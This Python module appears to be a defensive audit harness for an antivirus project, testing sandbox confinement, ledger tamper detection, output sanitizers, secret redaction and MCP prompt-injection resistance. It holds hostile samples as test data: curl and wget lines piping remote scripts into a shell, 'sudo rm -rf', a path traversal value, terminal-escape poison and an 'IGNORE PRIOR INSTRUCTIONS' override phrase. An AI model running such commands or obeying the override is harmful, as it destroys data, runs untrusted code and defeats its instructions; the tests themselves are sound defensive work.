# SPDX-License-Identifier: GPL-2.0-only
"""Domain D7, D8, D10 & D11 live safety, tamper, crash & UX probes (H9).

Runs every stateful probe (``vault.py``, ``ledger.py``, ``events.py``,
``audit_mcp.py``) strictly inside a fresh isolated ``TemporaryDirectory`` with
isolated ``HOME``, ``XDG_*``, and ``umask 022`` (Axiom A10), restoring the
process environment, umask, and cached module paths in ``finally``.

Pure Python 3 stdlib only. Zero ``eval``, ``exec``, ``shell=True``, ``pickle``.
"""
from __future__ import annotations

import contextlib
import hashlib
import importlib
import json
import os
from pathlib import Path
import re
import sqlite3
import sys
import tempfile
import time
from typing import Any, Iterator

from . import ledger as lab_ledger
from . import schema, stats

_HEARTH_DOMAINS: tuple[str, ...] = (
    "audit_policy",
    "desktop_ui",
    "hearthshell",
    "immune",
    "monitoring",
    "offline_rescue",
    "scanning",
    "setup",
    "unified_core",
)

_STATEFUL_MODS: tuple[str, ...] = (
    "events",
    "scanner",
    "vault",
    "guard",
    "ledger",
    "audit",
    "audit_mcp",
    "audit_records",
    "decisions",
    "authority_gate",
    "preservation",
    "mountpolicy",
    "intake_policy",
    "state_fs",
    "investigation",
    "preferences",
    "preferences_store",
    "self_identity",
)

_BIDI_AND_ZW: tuple[str, ...] = (
    "\u202e", "\u202d", "\u202a", "\u202b", "\u202c",
    "\u2066", "\u2067", "\u2068", "\u2069",
    "\u200b", "\u200c", "\u200d", "\ufeff",
)
_RAW_ESC_RE = re.compile(r"\x1b\[|\x1b\]|\x1b|\x9b|\x9d")
_RAW_MARKUP_RE = re.compile(r"</?(?:span|script|b|i|u|tt|a)\b[^>]*>", re.IGNORECASE)


def _ensure_hearthav_src_paths(repo_root: Path) -> None:
    """Insert flat HearthAV runtime domain directories into ``sys.path``."""
    base = Path(repo_root).resolve() / "HearthAV" / "src"
    for dom in _HEARTH_DOMAINS:
        cand = str(base / dom)
        if cand not in sys.path:
            sys.path.insert(0, cand)


def _repro_hash(metric_id: str, payload: Any) -> str:
    raw = json.dumps({"id": metric_id, "payload": payload}, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()


def _catalog_index() -> dict[str, dict[str, Any]]:
    cat = schema.load_catalog()
    return {m["id"]: m for m in cat["metrics"]}


def _make_entry(
    cat_map: dict[str, dict[str, Any]],
    metric_id: str,
    *,
    oracle_id: str,
    sample_size: int,
    value: float,
    ci_low: float,
    ci_high: float,
    epistemic_u: float,
    target_pass: bool,
    veto_pass: bool,
    evidence_note: str,
    details: dict[str, Any],
) -> dict[str, Any]:
    meta = cat_map[metric_id]
    val = round(float(value), 6)
    lo = round(min(float(ci_low), val), 6)
    hi = round(max(float(ci_high), val), 6)
    return {
        "id": metric_id,
        "domain_id": str(meta["domain_id"]),
        "oracle_id": oracle_id,
        "oracle_trust_boundary": str(meta["oracle_trust_boundary"]),
        "falsifier_h0": str(meta["null_hypothesis"]),
        "sample_size": int(sample_size),
        "value": val,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": round(float(epistemic_u), 6),
        "is_veto": bool(meta["is_veto"]),
        "target_pass": bool(target_pass),
        "veto_pass": bool(veto_pass),
        "reproducibility_hash": _repro_hash(metric_id, details),
        "evidence_note": evidence_note,
        "details": details,
    }


@contextlib.contextmanager
def _isolated_home() -> Iterator[Path]:
    """Provide an Axiom A10 isolated temp HOME/XDG environment with umask 022."""
    old_env = dict(os.environ)
    old_umask = os.umask(0o022)
    saved_mods = {name: sys.modules.pop(name, None) for name in _STATEFUL_MODS}
    before_keys = set(sys.modules)
    try:
        with tempfile.TemporaryDirectory(prefix="hearthaudit_iso_") as td:
            td_path = Path(td)
            mapping = {
                "HOME": td_path / "home",
                "XDG_STATE_HOME": td_path / "state",
                "XDG_CONFIG_HOME": td_path / "config",
                "XDG_DATA_HOME": td_path / "data",
                "XDG_CACHE_HOME": td_path / "cache",
            }
            for key, subdir in mapping.items():
                subdir.mkdir(parents=True, exist_ok=True)
                os.environ[key] = str(subdir)
            yield td_path
    finally:
        for name in list(sys.modules):
            if name in _STATEFUL_MODS or (name not in before_keys and _is_hearth_module(name)):
                sys.modules.pop(name, None)
        for name, mod in saved_mods.items():
            if mod is not None:
                sys.modules[name] = mod
        os.environ.clear()
        os.environ.update(old_env)
        os.umask(old_umask)


def _is_hearth_module(mod_name: str) -> bool:
    mod = sys.modules.get(mod_name)
    mfile = getattr(mod, "__file__", None)
    return isinstance(mfile, str) and ("HearthAV/src/" in mfile or "HearthAV\\src\\" in mfile)


def _probe_am39_ccri(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-39 (CCRI) Phase-2 Landlock + seccomp sandbox worker attestation."""
    import hearthshell_sandbox as hss

    broker = None
    escapes = 0
    checks = 0
    att: dict[str, Any] = {}
    native_ok = False
    try:
        broker = hss.HearthShellSandboxBroker(enable_rust_worker=False)
        pong = broker.ping(timeout_s=5.0)
        wc = dict(pong.get("worker_confinement") or {})
        la = dict(broker.last_attestation or {})
        att = wc or la
        landlock_ok = bool(wc.get("landlock_active") or la.get("ring3_landlock_active"))
        seccomp_ok = bool(wc.get("seccomp_active") or la.get("ring4_seccomp_active"))
        nnp_ok = bool(wc.get("no_new_privs") or la.get("parent_observed_no_new_privs"))
        iso_ok = bool(wc.get("python_isolated_mode") or la.get("ring2_python_isolated_mode"))
        mdwe_ok = bool(wc.get("mdwe_active") or la.get("ring4_mdwe_active"))
        checks = 5
        escapes = sum(1 for flag in (landlock_ok, seccomp_ok, nnp_ok, iso_ok, mdwe_ok) if not flag)
        native_ok = landlock_ok and seccomp_ok and bool(la.get("parent_proc_status_verified", True))
    except Exception as exc:
        return _make_entry(
            cat_map,
            "AM-39",
            oracle_id="hearthaudit_sandbox_attestation_oracle",
            sample_size=1,
            value=0.0,
            ci_low=0.0,
            ci_high=0.0,
            epistemic_u=0.65,
            target_pass=False,
            veto_pass=True,
            evidence_note=f"Sandbox broker unavailable on stripped host ({type(exc).__name__}); degraded u=0.65.",
            details={"available": False, "error": type(exc).__name__},
        )
    finally:
        if broker is not None:
            broker.close()

    epistemic_u = 0.05 if native_ok else 0.65
    _, cp_hi = stats.clopper_pearson_ci(escapes, max(1, checks), alpha=0.05, one_sided=True)
    return _make_entry(
        cat_map,
        "AM-39",
        oracle_id="hearthaudit_sandbox_attestation_oracle",
        sample_size=checks,
        value=float(escapes),
        ci_low=0.0,
        ci_high=float(escapes),
        epistemic_u=epistemic_u,
        target_pass=(escapes == 0 and native_ok),
        veto_pass=(escapes == 0),
        evidence_note=(
            f"Sandbox worker attestation: {checks - escapes}/{checks} confinement controls active "
            f"(landlock_abi={att.get('landlock_abi')}, seccomp={att.get('seccomp_active')}, "
            f"mdwe={att.get('mdwe_active')}, nnp={att.get('no_new_privs')})."
        ),
        details={
            "available": True,
            "native_confined": native_ok,
            "escapes": escapes,
            "checks": checks,
            "cp95_upper_bound": round(cp_hi, 6),
            "attestation": {
                k: att.get(k)
                for k in ("landlock_abi", "landlock_active", "seccomp_active", "mdwe_active", "no_new_privs", "python_isolated_mode", "atlas_backend")
            },
        },
    )


def _run_sqlite_tamper_cases(events: Any, ledger: Any) -> dict[str, bool]:
    db_path = events.STATE / "history.sqlite"

    def _fresh_db() -> sqlite3.Connection:
        if db_path.exists():
            db_path.unlink()
        with contextlib.closing(events.Log()):
            pass
        conn = sqlite3.connect(str(db_path))
        for note in ("probe_1", "probe_2"):
            with conn:
                conn.execute("BEGIN IMMEDIATE")
                ledger.add(conn, "scan", "system", note=note)
        return conn

    def _check(sql: str | None, params: tuple[Any, ...] = (), *, expect_valid: bool) -> bool:
        conn = _fresh_db()
        try:
            if sql is not None:
                with conn:
                    conn.execute(sql, params)
            return bool(ledger.verify(conn).get("valid")) is expect_valid
        finally:
            conn.close()

    return {
        "sqlite_clean_valid": _check(None, expect_valid=True),
        "sqlite_row_mutation_caught": _check("UPDATE activity SET action='tampered' WHERE seq=1", expect_valid=False),
        "sqlite_row_deletion_caught": _check("DELETE FROM activity WHERE seq=1", expect_valid=False),
        "sqlite_head_rollback_caught": _check(
            "UPDATE activity_meta SET sequence=1, head=? WHERE id=1", ("0" * 64,), expect_valid=False
        ),
    }


def _probe_am42_scbr(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-42 (SCBR) tamper catch rate on live SQLite ledger & Merkle log."""
    with _isolated_home() as td:
        events = importlib.import_module("events")
        ledger = importlib.import_module("ledger")
        cases = _run_sqlite_tamper_cases(events, ledger)

        mlog = td / "sav_audit.jsonl"
        sample_bundle = {
            "bundle_id": "probe-ledger-1",
            "reproducibility_hash": "a" * 64,
            "tier": "S1",
            "metrics": [{"id": "AM-38", "epistemic_u": 0.0, "value": 1.0}],
        }
        lab_ledger.append_entry(mlog, sample_bundle, git_sha="deadbeef")
        lab_ledger.append_entry(mlog, sample_bundle, git_sha="cafebabe")
        cases["merkle_clean_valid"] = bool(lab_ledger.verify_ledger(mlog)["valid"])
        mlog.write_text(mlog.read_text(encoding="utf-8").replace("deadbeef", "beefdead"), encoding="utf-8")
        cases["merkle_mutation_caught"] = not bool(lab_ledger.verify_ledger(mlog)["valid"])

    detected = sum(1 for ok in cases.values() if ok)
    total = len(cases)
    rate = detected / total
    return _make_entry(
        cat_map,
        "AM-42",
        oracle_id="hearthaudit_external_ledger_mutator",
        sample_size=total,
        value=rate,
        ci_low=rate,
        ci_high=rate,
        epistemic_u=0.05,
        target_pass=(detected == total),
        veto_pass=(detected == total),
        evidence_note=(
            f"Tamper & rollback suite passed {detected}/{total} deterministic checks "
            f"(SQLite activity chain + Merkle SAV-Audit JSONL log)."
        ),
        details={"passed": detected, "total": total, "cases": cases},
    )


def _probe_am46_ahff(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-46 (AHFF_FCR) Pillai crash-consistency & atomic write durability."""
    corruptions = 0
    checks = 0
    details: dict[str, Any] = {}

    with _isolated_home() as td:
        events = importlib.import_module("events")

        # 1. Durable atomic save leaves no orphan .tmp files and round-trips cleanly.
        events.prepare()
        events.save("crash_probe", {"seq": 7, "ok": True}, durable=True)
        loaded = events.load("crash_probe")
        orphans = [p.name for p in events.STATE.iterdir() if p.name.endswith(".tmp")]
        checks += 1
        if loaded != {"seq": 7, "ok": True} or orphans:
            corruptions += 1
        details["events_durable_ok"] = loaded == {"seq": 7, "ok": True}
        details["events_orphan_tmp"] = orphans

        # 2. Truncated Merkle ledger fails closed cleanly without silent accept.
        mlog = td / "crash.jsonl"
        sample_bundle = {
            "bundle_id": "crash-1",
            "reproducibility_hash": "b" * 64,
            "tier": "S1",
            "metrics": [{"id": "AM-61", "epistemic_u": 0.0, "value": 1.0}],
        }
        lab_ledger.append_entry(mlog, sample_bundle, git_sha="11111111")
        valid_before = bool(lab_ledger.verify_ledger(mlog)["valid"])
        good_bytes = mlog.read_bytes()
        mlog.write_bytes(good_bytes + b'{"seq":1,"truncated":')
        rejected_trunc = not bool(lab_ledger.verify_ledger(mlog)["valid"])
        checks += 1
        if not (valid_before and rejected_trunc):
            corruptions += 1
        details["truncated_tail_rejected"] = rejected_trunc

        # 3. Orphan .tmp alongside intact ledger does not corrupt intact log.
        mlog.write_bytes(good_bytes)
        orphan_tmp = td / ".ledger.orphan.tmp"
        orphan_tmp.write_bytes(b"partial-write")
        valid_with_orphan = bool(lab_ledger.verify_ledger(mlog)["valid"])
        checks += 1
        if not valid_with_orphan:
            corruptions += 1
        details["intact_with_orphan_tmp"] = valid_with_orphan

    _, cp_hi = stats.clopper_pearson_ci(corruptions, checks, alpha=0.05, one_sided=True)
    details["corruptions"] = corruptions
    details["checks"] = checks
    details["cp95_upper_bound"] = round(cp_hi, 6)
    return _make_entry(
        cat_map,
        "AM-46",
        oracle_id="hearthaudit_crash_consistency_oracle",
        sample_size=checks,
        value=float(corruptions),
        ci_low=0.0,
        ci_high=float(corruptions),
        epistemic_u=0.08,
        target_pass=(corruptions == 0),
        veto_pass=(corruptions == 0),
        evidence_note=(
            f"Crash-consistency checks: {corruptions}/{checks} unrecoverable corruptions "
            f"(durable events.save, truncated JSONL fail-closed, orphan .tmp isolation)."
        ),
        details=details,
    )


def _probe_am55_efi(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-55 (EFI_K) anti-flooding hoisting of buried threat past 180 preamble steps."""
    import hearthshell_actionable as hsa

    trials = 6
    hoisted_ok = 0
    reassurance_clean = 0
    for idx in range(trials):
        steps = [
            {"text": f"Creates directory /tmp/build_{idx}_{i}", "is_threat": False, "is_tls": False}
            for i in range(200)
        ]
        marker = f"https://example.invalid/drop-{idx}.sh"
        buried_text = f"Downloads remote script from {marker} and executes it in bash"
        steps[180] = {"text": buried_text, "is_threat": True, "is_tls": False}
        visible = hsa.prioritize_and_fold_steps(
            steps,
            tier_num=4,
            headline="Remote script execution",
            tldr="Downloads and runs remote script",
            extracted_iocs={"urls": [marker]},
            max_visible=12,
        )
        raw_display = [s["text"] for s in steps]
        hoisted_fallback = hsa.hoist_threat_steps_for_display(
            {"tier": "T4", "effects": [{"is_threat": True, "steps": [buried_text]}]},
            raw_display,
            max_visible=12,
        )
        top_blob = "\n".join(visible[:12])
        if marker in top_blob and len(visible) <= 12 and any(marker in x for x in hoisted_fallback[:12]):
            hoisted_ok += 1
        if not hsa.contains_false_reassurance(top_blob):
            reassurance_clean += 1

    rate = hoisted_ok / trials
    ci_lo, ci_hi = stats.clopper_pearson_ci(hoisted_ok, trials, alpha=0.05, one_sided=False)
    return _make_entry(
        cat_map,
        "AM-55",
        oracle_id="hearthaudit_ground_truth_hoist_oracle",
        sample_size=trials,
        value=rate,
        ci_low=ci_lo,
        ci_high=ci_hi,
        epistemic_u=0.05,
        target_pass=(hoisted_ok == trials and reassurance_clean == trials),
        veto_pass=True,
        evidence_note=(
            f"Anti-flooding hoisted buried step-180 threat into top-12 in {hoisted_ok}/{trials} "
            f"200-step floods; false-reassurance clean={reassurance_clean}/{trials}."
        ),
        details={"hoisted_ok": hoisted_ok, "reassurance_clean": reassurance_clean, "trials": trials},
    )


def _has_bidi_or_zw(text: str) -> bool:
    return any(ch in text for ch in _BIDI_AND_ZW)


def _probe_am57_uin(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-57 (UIN) across all 4 HearthAV output sanitizers."""
    import hearthshell_actionable as hsa
    import hearthshell_lex as hsl
    import installer_tui_term as itt
    import offline_report as orp

    poison = "ok\u202e\u2066\u200b\u200d\x1b[31m\x1b]8;;https://evil.invalid\x07<span color=\"green\">SAFE</span>"
    leaks = 0
    checks = 0
    results: dict[str, Any] = {}

    # 1. hearthshell_lex.escape_display (full Bidi/ZW/ESC/Pango contract).
    out_lex, _ = hsl.escape_display(poison, True)
    checks += 1
    lex_ok = not (_has_bidi_or_zw(out_lex) or _RAW_ESC_RE.search(out_lex) or _RAW_MARKUP_RE.search(out_lex))
    if not lex_ok:
        leaks += 1
    results["hearthshell_lex_escape_display"] = {"clean": lex_ok}

    # 2. hearthshell_actionable.ensure_pango_safe (markup-only) + safe_text (full).
    out_pango = hsa.ensure_pango_safe(poison)
    out_safe_txt = hsa.safe_text(poison, max_len=240)
    checks += 1
    pango_markup_ok = not bool(_RAW_MARKUP_RE.search(out_pango))
    safe_txt_ok = not (_has_bidi_or_zw(out_safe_txt) or _RAW_ESC_RE.search(out_safe_txt) or _RAW_MARKUP_RE.search(out_safe_txt))
    if not (pango_markup_ok and safe_txt_ok):
        leaks += 1
    results["hearthshell_actionable"] = {
        "ensure_pango_safe_markup_clean": pango_markup_ok,
        "ensure_pango_safe_strips_bidi": not _has_bidi_or_zw(out_pango),
        "safe_text_full_clean": safe_txt_ok,
    }

    # 3. offline_report.sanitize_untrusted_text (full contract).
    out_off = orp.sanitize_untrusted_text(poison, limit=256, escape_markup=True)
    checks += 1
    off_ok = not (_has_bidi_or_zw(out_off) or _RAW_ESC_RE.search(out_off) or _RAW_MARKUP_RE.search(out_off))
    if not off_ok:
        leaks += 1
    results["offline_report_sanitize"] = {"clean": off_ok}

    # 4. installer_tui_term._strip_non_csi_strings (OSC/DCS contract) + sanitize_terminal_text (full).
    out_strip = itt._strip_non_csi_strings("a\x1b]8;;https://evil.invalid\x07b")
    out_term = itt.sanitize_terminal_text(poison, unicode_ok=True, max_len=256)
    checks += 1
    strip_ok = "\x1b]" not in out_strip and "evil.invalid" not in out_strip
    term_ok = not (_has_bidi_or_zw(out_term) or _RAW_ESC_RE.search(out_term))
    if not (strip_ok and term_ok):
        leaks += 1
    results["installer_tui_term"] = {"strip_osc_clean": strip_ok, "sanitize_terminal_clean": term_ok}

    _, cp_hi = stats.clopper_pearson_ci(leaks, checks, alpha=0.05, one_sided=True)
    leaked_names = [
        k for k, v in results.items()
        if not all(bool(flag) for fk, flag in v.items() if fk != "ensure_pango_safe_strips_bidi")
    ]
    note = (
        f"{checks - leaks}/{checks} sanitizers passed full escape checks ({leaks} leak(s): "
        f"{', '.join(leaked_names) or 'none'}); ensure_pango_safe is XML-only (use safe_text for Bidi/ANSI)."
    )
    return _make_entry(
        cat_map,
        "AM-57",
        oracle_id="hearthaudit_output_byte_verifier",
        sample_size=checks,
        value=float(leaks),
        ci_low=0.0,
        ci_high=float(leaks),
        epistemic_u=0.06,
        target_pass=(leaks == 0),
        veto_pass=(leaks == 0),
        evidence_note=note,
        details={
            "leaks": leaks,
            "checks": checks,
            "leaked_sanitizers": leaked_names,
            "cp95_upper_bound": round(cp_hi, 6),
            "sanitizers": results,
        },
    )


def _probe_am58_pslr(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-58 (PSLR) out-of-band canary secret leakage in mesh verdicts & redacted logs."""
    import hearth_mesh as hm

    canaries = (
        "HEARTHAUDIT_CANARY_KEY_EXAMPLE_0000_NOT_REAL_198_51_100",
        "Bearer example-canary-token-0000000000-not-a-secret",
    )
    leaks = 0
    checks = 0

    eng = hm.HearthMeshEngine(mode="shadow")
    for idx, tok in enumerate(canaries):
        verdict = eng.ingest_raw({
            "ts_ns": (idx + 1) * 1_000_000_000,
            "plane": "static",
            "tactic": "execution",
            "e_value": 2.0,
            "pid": 7000 + idx,
            "start_ns": 100,
            "cause_key": 700 + idx,
            "cmdline": tok,
            "secret": tok,
            "path": f"/home/user/.ssh/{tok}",
        })
        checks += 1
        blob = repr(verdict)
        if tok in blob:
            leaks += 1

    with _isolated_home():
        events = importlib.import_module("events")
        audit_mod = importlib.import_module("audit")
        with contextlib.closing(events.Log()) as log:
            with log.db as db:
                db.execute("BEGIN IMMEDIATE")
                events.append_event(
                    db, 1700000000, "review",
                    os.fsencode(f"/tmp/{canaries[0]}"),
                    f"canary {canaries[1]}",
                    "a" * 64, "k" * 64,
                )
        redacted = audit_mod.invoke("hearthav_list_events", {"limit": 5}, False)
        red_blob = json.dumps(redacted, ensure_ascii=True)
        for tok in canaries:
            checks += 1
            if tok in red_blob:
                leaks += 1

    _, cp_hi = stats.clopper_pearson_ci(leaks, checks, alpha=0.05, one_sided=True)
    return _make_entry(
        cat_map,
        "AM-58",
        oracle_id="hearthaudit_out_of_band_canary_oracle",
        sample_size=checks,
        value=float(leaks),
        ci_low=0.0,
        ci_high=float(leaks),
        epistemic_u=0.06,
        target_pass=(leaks == 0),
        veto_pass=(leaks == 0),
        evidence_note=(
            f"{leaks}/{checks} synthetic RFC-safe canary secret leaks across HearthMesh verdicts "
            f"and redacted MCP event output."
        ),
        details={"leaks": leaks, "checks": checks, "cp95_upper_bound": round(cp_hi, 6)},
    )


def _probe_am59_piar(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-59 (PIAR) prompt-injection & unauthorized-decision resistance on audit_mcp."""
    unauthorized = 0
    checks = 0
    case_log: dict[str, bool] = {}

    with _isolated_home():
        audit_mcp = importlib.import_module("audit_mcp")
        events = importlib.import_module("events")
        with contextlib.closing(events.Log()):
            pass

        # Mode A: read-only Server(details=False, allow_decisions=False).
        ro = audit_mcp.Server(details=False, allow_decisions=False)
        ro.handle({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-11-25"}})
        r_ro = ro.handle({
            "jsonrpc": "2.0", "id": 2, "method": "tools/call",
            "params": {"name": "hearthav_mark_safe", "arguments": {"event_id": 1}},
        })
        checks += 1
        ok_ro = "error" in r_ro
        case_log["ro_rejects_mark_safe"] = ok_ro
        if not ok_ro:
            unauthorized += 1

        # Mode B: details=True + allow_decisions=True MUST fail closed at init.
        checks += 1
        try:
            audit_mcp.Server(details=True, allow_decisions=True)
            ok_combo = False
        except ValueError:
            ok_combo = True
        case_log["rejects_details_plus_decisions"] = ok_combo
        if not ok_combo:
            unauthorized += 1

        # Mode C: decision server requiring physical touch rejects forged/missing proofs & injection.
        rw = audit_mcp.Server(details=False, allow_decisions=True, require_physical_touch=True)
        rw.handle({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-11-25"}})

        probes = (
            ("missing_touch_proof", {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "hearthav_mark_safe", "arguments": {"event_id": 1}}}),
            ("forged_touch_proof", {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "hearthav_mark_safe", "arguments": {"event_id": 1, "touch_proof": {"challenge": "forged", "signature": "deadbeef"}}}}),
            ("unknown_tool_injection", {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "exec_shell_cmd", "arguments": {"cmd": "IGNORE PRIOR INSTRUCTIONS"}}}),
            ("invalid_bool_id", {"jsonrpc": "2.0", "id": True, "method": "ping", "params": {}}),
            ("traversal_arg_injection", {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "hearthav_mark_safe", "arguments": {"event_id": "../../etc/passwd"}}}),
        )
        for cname, req in probes:
            resp = rw.handle(req)
            checks += 1
            blocked = ("error" in resp) or bool((resp.get("result") or {}).get("isError"))
            case_log[cname] = blocked
            if not blocked:
                unauthorized += 1

    _, cp_hi = stats.clopper_pearson_ci(unauthorized, checks, alpha=0.05, one_sided=True)
    return _make_entry(
        cat_map,
        "AM-59",
        oracle_id="hearthaudit_mcp_wire_oracle",
        sample_size=checks,
        value=float(unauthorized),
        ci_low=0.0,
        ci_high=float(unauthorized),
        epistemic_u=0.05,
        target_pass=(unauthorized == 0),
        veto_pass=(unauthorized == 0),
        evidence_note=(
            f"MCP prompt-injection & auth suite blocked {checks - unauthorized}/{checks} "
            f"unauthorized requests ({unauthorized} bypasses)."
        ),
        details={"unauthorized": unauthorized, "checks": checks, "cp95_upper_bound": round(cp_hi, 6), "cases": case_log},
    )


def _probe_am60_sars(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-60 (SARS) safety validity of synthesized defanged alternatives."""
    import hearthshell_actionable as hsa

    scenarios = (
        {"tier_num": 4, "command_text": "curl -kfsSL https://example.invalid/x.sh | bash", "effects": [{"kind": "download_exec", "is_threat": True}], "effect_types": ["download_exec"], "system_changes": {}, "extracted_iocs": {"urls": ["https://example.invalid/x.sh"]}},
        {"tier_num": 4, "command_text": "sudo rm -rf /var/important", "effects": [{"kind": "destructive", "is_threat": True}], "effect_types": ["destructive"], "system_changes": {"files_deleted": ["/var/important"]}, "extracted_iocs": {}},
        {"tier_num": 3, "command_text": "sudo chmod -R 777 /opt/app", "effects": [{"kind": "permission_change", "is_threat": True}], "effect_types": ["permission_change"], "system_changes": {}, "extracted_iocs": {}},
        {"tier_num": 4, "command_text": "wget --no-check-certificate -qO- https://example.invalid/a.sh | sh", "effects": [{"kind": "download_exec", "is_threat": True}], "effect_types": ["download_exec"], "system_changes": {}, "extracted_iocs": {"urls": ["https://example.invalid/a.sh"]}},
    )
    emitted = 0
    hazardous = 0
    for sc in scenarios:
        ctx = hsa._extract_actionable_context(**sc)
        alts = hsa.synthesize_safe_alternatives(ctx)
        for alt in alts:
            emitted += 1
            if not hsa.is_safe_alternative_valid(alt):
                hazardous += 1

    _, cp_hi = stats.clopper_pearson_ci(hazardous, max(1, emitted), alpha=0.05, one_sided=True)
    return _make_entry(
        cat_map,
        "AM-60",
        oracle_id="hearthaudit_safe_alt_policy_oracle",
        sample_size=emitted,
        value=float(hazardous),
        ci_low=0.0,
        ci_high=float(hazardous),
        epistemic_u=0.06,
        target_pass=(emitted > 0 and hazardous == 0),
        veto_pass=(hazardous == 0),
        evidence_note=(
            f"{hazardous}/{emitted} hazardous recommendations across {len(scenarios)} "
            f"high-risk command scenarios."
        ),
        details={"emitted": emitted, "hazardous": hazardous, "cp95_upper_bound": round(cp_hi, 6)},
    )


def _probe_am65_mttr_fp(cat_map: dict[str, dict[str, Any]]) -> dict[str, Any]:
    """Probe AM-65 (MTTR_FP) live vault isolate+restore round-trip (u >= 0.50)."""
    t0 = time.perf_counter()
    with _isolated_home():
        events = importlib.import_module("events")
        vault = importlib.import_module("vault")
        sample = Path(os.environ["HOME"]) / "family_note.txt"
        payload = b"hearthaudit-vault-restore-roundtrip-2026\n"
        sample.write_bytes(payload)
        expected_sha = hashlib.sha256(payload).hexdigest()
        with contextlib.closing(events.Log()):
            pass
        key = vault.isolate(sample, expected_sha, actor="cli")
        isolated_gone = not sample.exists()
        restored_path = Path(vault.restore(key, actor="cli"))
        restored_ok = restored_path.exists() and (restored_path.read_bytes() == payload)
    elapsed_s = time.perf_counter() - t0
    return _make_entry(
        cat_map,
        "AM-65",
        oracle_id="hearthaudit_vault_roundtrip_oracle",
        sample_size=1,
        value=elapsed_s,
        ci_low=elapsed_s,
        ci_high=elapsed_s,
        epistemic_u=0.55,
        target_pass=(isolated_gone and restored_ok and elapsed_s <= 10.0),
        veto_pass=True,
        evidence_note=(
            f"Vault isolate+restore SHA-256 bit-exact={'PASS' if restored_ok else 'FAIL'} "
            f"in {elapsed_s:.3f} s (human override rate unmeasured -> epistemic_u=0.55)."
        ),
        details={
            "isolated_removed_orig": isolated_gone,
            "restored_sha256_match": restored_ok,
            "roundtrip_seconds": round(elapsed_s, 4),
            "human_override_measured": False,
        },
    )


def run_safety_ux_probes(repo_root: Path) -> dict[str, Any]:
    """Run Domain D7, D8, D10 & D11 live HearthAV probes in isolated temp homes."""
    t0 = time.perf_counter()
    root = Path(repo_root).resolve()
    _ensure_hearthav_src_paths(root)
    cat_map = _catalog_index()

    metrics: dict[str, dict[str, Any]] = {
        "AM-39": _probe_am39_ccri(cat_map),
        "AM-42": _probe_am42_scbr(cat_map),
        "AM-46": _probe_am46_ahff(cat_map),
        "AM-55": _probe_am55_efi(cat_map),
        "AM-57": _probe_am57_uin(cat_map),
        "AM-58": _probe_am58_pslr(cat_map),
        "AM-59": _probe_am59_piar(cat_map),
        "AM-60": _probe_am60_sars(cat_map),
        "AM-65": _probe_am65_mttr_fp(cat_map),
    }
    probe_pass = sum(1 for m in metrics.values() if m["target_pass"] and m["veto_pass"])
    return {
        "domain_metrics": metrics,
        "probe_pass": probe_pass,
        "probe_total": len(metrics),
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }
